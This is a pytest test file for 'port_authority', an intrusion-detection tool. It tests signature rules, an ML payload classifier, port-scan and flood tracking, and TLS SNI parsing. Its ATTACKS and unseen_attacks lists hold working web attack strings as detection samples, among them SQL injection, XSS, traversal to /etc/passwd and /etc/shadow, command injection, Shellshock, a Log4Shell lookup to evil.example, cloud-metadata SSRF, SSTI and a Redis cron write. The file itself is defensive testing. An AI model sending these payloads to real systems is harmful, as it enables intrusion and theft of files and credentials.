import time

import pytest

from port_authority.config import BehaviorConfig
from port_authority.engine.behavior import BehaviorTracker
from port_authority.engine.model import PayloadModel
from port_authority.engine.normalize import extract_sni, is_probably_binary, normalize, shannon_entropy
from port_authority.engine.rules import RuleEngine, load_custom_rules

from .conftest import http

ATTACKS = {
    "PA-1001": http("/p?id=1%20UNION%20ALL%20SELECT%20user,pass%20FROM%20users"),
    "PA-1002": http("/login?u=admin%27%20OR%201=1--"),
    "PA-1003": http("/p?id=1'%20AND%20SLEEP(5)--"),
    "PA-2001": http("/c?msg=%3Cscript%3Ealert(1)%3C/script%3E"),
    "PA-2002": http("/c?msg=<img src=x onerror=alert(1)>"),
    "PA-3002": http("/download?f=..%2f..%2f..%2fetc%2fpasswd"),
    "PA-4001": http("/ping?host=127.0.0.1;cat%20/etc/hosts"),
    "PA-4003": http("/cgi-bin/test", ua="() { :; }; /bin/bash -c 'id'"),
    "PA-5001": http("/", ua="${jndi:ldap://evil.example/a}"),
    "PA-5002": http("/", ua="${${lower:j}ndi:${lower:l}dap://x/a}"),
    "PA-5003": http("/?class.module.classLoader.resources.context.parent.pipeline.first.pattern=x"),
    "PA-6001": http("/index.php?page=php://filter/convert.base64-encode/resource=index"),
    "PA-7001": http("/fetch?url=http://169.254.169.254/latest/meta-data/"),
    "PA-7101": http("/x?n={{config.__class__.__init__.__globals__}}"),
    "PA-8001": http("/.git/config"),
    "PA-8002": http("/", ua="sqlmap/1.7.2#stable"),
    "PA-9001": "CONFIG SET dir /var/spool/cron\r\n",
}
BENIGN = [
    http("/search?q=union+station+hours"),
    http("/search?q=how+to+select+all+in+excel"),
    http("/scripts/main.js"),
    http("/products/drop-shipping?page=2&id=5"),
    http("/blog/sleep-tips-for-new-parents"),
    http("/search?q=O%27Reilly+books&sort=asc"),
    http("/environment/settings"),
    http("/api/v1/orders?sort=-created_at&limit=50"),
    "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5",
    "EHLO mail.example.com",
]


@pytest.fixture(scope="module")
def engine():
    return RuleEngine()


@pytest.mark.parametrize("rule_id,payload", sorted(ATTACKS.items()))
def test_rules_detect_attacks(engine, rule_id, payload):
    ids = {m.rule_id for m in engine.scan(normalize(payload))}
    assert rule_id in ids


@pytest.mark.parametrize("payload", BENIGN)
def test_rules_ignore_benign(engine, payload):
    assert engine.scan(normalize(payload)) == []


def test_byte_rule_java_serialization(engine):
    assert [m.rule_id for m in engine.scan("", b"\x00\xac\xed\x00\x05sr\x00")] == ["PA-5006"]


def test_combine_bonus_for_multiple_categories(engine):
    matches = engine.scan(normalize(http("/x?a=' OR 1=1--&b=<script>")))
    assert RuleEngine.combine(matches) > max(m.score for m in matches)


def test_custom_rules(tmp_path):
    (tmp_path / "local.toml").write_text(
        '[[rule]]\nid = "LOCAL-1"\nname = "legacy panel"\ncategory = "recon"\nscore = 70\npattern = "/old-admin/"\n'
    )
    (tmp_path / "broken.toml").write_text('[[rule]]\nid = "X"\nscore = 500\npattern = "("\n')
    rules = load_custom_rules(str(tmp_path))
    assert [r.id for r in rules] == ["LOCAL-1"]


def test_normalize_decodes_evasions():
    assert "union select" in normalize("UNION/**/SELECT")
    assert "../../etc/passwd" in normalize("..%252f..%252fetc%252fpasswd")
    assert "<script>" in normalize("&lt;script&gt;")


def test_bundled_model_separates_classes():
    model = PayloadModel.load()
    assert model.metrics["test"]["false_positive_rate"] <= 0.02
    unseen_attacks = [
        http("/view?file=....//....//....//....//etc//shadow"),
        http("/q?id=-7%20UnIoN%20sElEcT%201,2,3,@@version--"),
        http("/x?t=<iframe/src=javascript:prompt(document.domain)>"),
    ]
    for text in unseen_attacks:
        assert model.predict_proba(normalize(text)) > 0.5, text
    for text in BENIGN:
        assert model.predict_proba(normalize(text)) < 0.5, text


def test_model_is_fast_enough():
    model = PayloadModel.load()
    text = normalize(http("/api/v1/items?" + "&".join(f"k{i}=value{i}" for i in range(60))))
    start = time.perf_counter()
    for _ in range(20):
        model.predict_proba(text)
    per_call_ms = (time.perf_counter() - start) / 20 * 1000
    assert per_call_ms < 50  # generous for slow CI runners; typically ~2-5 ms


def test_behavior_portscan_and_flood():
    tracker = BehaviorTracker(BehaviorConfig(portscan_ports=10, conn_rate_limit=50))
    now = 1000.0
    score = 0
    for port in range(1, 12):
        score, reasons = tracker.observe_connection("203.0.113.1", port, True, now)
    assert score == 85 and "port scan" in reasons[0]
    results = [tracker.observe_connection("203.0.113.2", 443, True, now) for _ in range(60)]
    floods = [(s, r) for s, r in results if any("flood" in x for x in r)]
    assert len(floods) == 1 and floods[0][0] == 80  # reported once, at the 50th connection
    # window expiry
    score, _ = tracker.observe_connection("203.0.113.1", 5000, True, now + 60)
    assert score == 0


def test_behavior_repeated_sweep_of_the_open_ports_is_banned():
    """Behind a cloud firewall only the open ports arrive: a scanner sweeps the same 10 over and over."""
    tracker = BehaviorTracker(BehaviorConfig())  # portscan_ports 15: 10 open ports never reach it
    open_ports = [22, 25, 53, 80, 143, 443, 465, 993, 8443, 8880]
    now, score, reasons = 1000.0, 0, []
    for i in range(60):
        score, reasons = tracker.observe_connection("203.0.113.9", open_ports[i % 10], True, now + i * 0.9)
        if score >= 90:
            break
    assert score == 92 and any("port sweep" in r for r in reasons) and i < 50


def test_behavior_uptime_monitor_checking_every_service_is_not_a_scan():
    tracker = BehaviorTracker(BehaviorConfig())
    open_ports = [22, 25, 53, 80, 143, 443, 465, 993, 8443, 8880]
    worst = 0
    for minute in range(30):  # every service once a minute, all within a few seconds
        for j, port in enumerate(open_ports):
            score, _ = tracker.observe_connection("198.51.100.7", port, True, 1000.0 + minute * 60 + j * 0.3)
            worst = max(worst, score)
    assert worst < 90


def test_behavior_http_errors():
    tracker = BehaviorTracker(BehaviorConfig(http_error_limit=5))
    for _ in range(4):
        assert tracker.observe_http("203.0.113.3", 404, 10.0)[0] == 0
    assert tracker.observe_http("203.0.113.3", 404, 10.0)[0] == 70


def test_behavior_binary_on_text_port():
    tracker = BehaviorTracker(BehaviorConfig())
    score, reasons = tracker.payload_anomaly(80, bytes(range(256)) * 4)
    assert score == 40 and "binary payload" in reasons[0]
    assert tracker.payload_anomaly(443, bytes(range(256)))[0] == 0


def test_tracker_memory_bounded():
    tracker = BehaviorTracker(BehaviorConfig(max_tracked_sources=100))
    for i in range(500):
        tracker.observe_connection(f"198.51.{i // 256}.{i % 256}", 80, True, 1.0)
    assert tracker.tracked_sources() == 100


def _client_hello(sni: bytes) -> bytes:
    import struct
    name = struct.pack("!BH", 0, len(sni)) + sni
    sni_ext = struct.pack("!HH", 0, len(name) + 2) + struct.pack("!H", len(name)) + name
    exts = struct.pack("!H", len(sni_ext)) + sni_ext
    body = b"\x03\x03" + b"\x00" * 32 + b"\x00" + b"\x00\x02\x13\x01" + b"\x01\x00" + exts
    hs = b"\x01" + struct.pack("!I", len(body))[1:] + body
    return b"\x16\x03\x01" + struct.pack("!H", len(hs)) + hs


def test_sni_extraction():
    hello = _client_hello(b"shop.example.com")
    assert extract_sni(hello) == "shop.example.com"
    assert is_probably_binary(hello)
    assert extract_sni(b"GET / HTTP/1.1") is None
    assert extract_sni(hello[:20]) is None


def test_entropy_of_one_repeated_byte_is_plain_zero():
    h = shannon_entropy(b"\x00" * 64)
    assert h == 0.0 and f"{h:.1f}" == "0.0"
    assert round(shannon_entropy(bytes(range(256))), 6) == 8.0
